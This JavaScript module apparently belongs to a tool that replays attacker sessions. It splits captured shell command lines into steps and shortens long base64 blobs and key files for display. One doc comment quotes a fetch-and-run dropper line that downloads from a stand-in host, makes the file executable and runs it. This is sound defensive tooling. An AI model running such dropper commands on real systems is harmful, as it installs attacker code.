/**
 * Taking an attacker's command line apart for display.
 *
 * Shared by the replay, the session timeline and the plain-English
 * explanations, so all three agree on what one step is.
 */

import { closingParen } from "./shell/lex";

/**
 * "cd /tmp; wget http://x/a; chmod +x a; ./a" -> its four steps.
 *
 * Attacks here usually arrive as one line of a dozen steps. Clamped as a
 * whole, the replay showed the first step and "+700 characters", which hid
 * the fetch and the run, the part worth watching. Splits on ; and newlines
 * outside quotes, so a key or a string with a semicolon in it stays whole.
 */
export const splitSteps = (command) => locateSteps(command).map(({ step }) => step);

/**
 * The same steps with the lines they stand on, counted from 1, for showing a
 * script with notes beside it. A step inside quotes can span several.
 *
 * @returns {Array<{ step: string, line: number, endLine: number }>}
 */
export function locateSteps(command) {
  const steps = [];
  let current = "";
  let start = 0; // where `current` began in the command
  let quote = null;
  // Counting on from the last step keeps this linear in a 100 kB script.
  let line = 1;
  let counted = 0;
  const lineAt = (index) => {
    for (; counted < index; counted++) if (command[counted] === "\n") line++;
    return line;
  };
  const push = (end) => {
    const step = current.trim();
    if (step) {
      const from = start + (current.length - current.trimStart().length);
      steps.push({ step, line: lineAt(from), endLine: lineAt(end - (current.length - current.trimEnd().length)) });
    }
    current = "";
    start = end + 1;
  };
  for (let i = 0; i < command.length; i++) {
    const ch = command[i];
    if (quote) {
      if (ch === "\\" && quote === '"') {
        current += ch + (command[i + 1] ?? "");
        i++;
        continue;
      }
      if (ch === quote) quote = null;
      current += ch;
    } else if (ch === "\\") {
      // Before a newline it joins two lines, and "\;" ends find's -exec, not
      // the command.
      current += ch + (command[i + 1] ?? "");
      i++;
    } else if (ch === "'" || ch === '"') {
      quote = ch;
      current += ch;
    } else if (ch === "#" && (i === 0 || /[\s;]/.test(command[i - 1]))) {
      // A comment runs to the end of its line. Read as code, the apostrophe
      // in "# don't" opens a quote and swallows the rest of the script.
      const end = command.indexOf("\n", i);
      const stop = end === -1 ? command.length : end;
      current += command.slice(i, stop);
      i = stop - 1;
    } else if (ch === "$" && command[i + 1] === "(" && command[closingParen(command, i + 1) - 1] === ")") {
      // $(a; b) is one value being worked out, not two steps of the attack.
      const stop = closingParen(command, i + 1);
      current += command.slice(i, stop);
      i = stop - 1;
    } else if (ch === ";" || ch === "\n") {
      push(i);
    } else {
      current += ch;
    }
  }
  push(command.length);
  return steps.length ? steps : [{ step: command, line: 1, endLine: lineAt(command.length) }];
}

// Droppers push keys and binaries through `echo` as one base64 run. Shown
// whole, one key filled the transcript, so a long run keeps its first
// characters (enough to read "ssh-rsa AAAAB3Nza") and the rest of the step
// stays on screen. A step still longer than MAX_COMMAND_CHARS shows its
// opening, which is where the intent is. The full text is on hover.
const MAX_COMMAND_CHARS = 160;
const BLOB = /[A-Za-z0-9+/=_-]{40,}/g;
const BLOB_KEEP = 16;
// A whole key file pasted into an echo: its header says all there is to say.
const PEM = /(-----BEGIN [A-Z0-9 ]+-----)[\s\S]*?-----END [A-Z0-9 ]+-----/g;

/** Shortens a step for display: key files, then blobs, then the length. */
export function compactStep(full) {
  let omitted = 0;
  let text = full.replace(PEM, (block, header) => {
    omitted += block.length - header.length;
    return `${header}…`;
  });
  text = text.replace(BLOB, (run) => {
    omitted += run.length - BLOB_KEEP;
    return `${run.slice(0, BLOB_KEEP)}…`;
  });
  if (text.length > MAX_COMMAND_CHARS) {
    omitted += text.length - MAX_COMMAND_CHARS;
    text = `${text.slice(0, MAX_COMMAND_CHARS)}…`;
  }
  return { text, omitted };
}
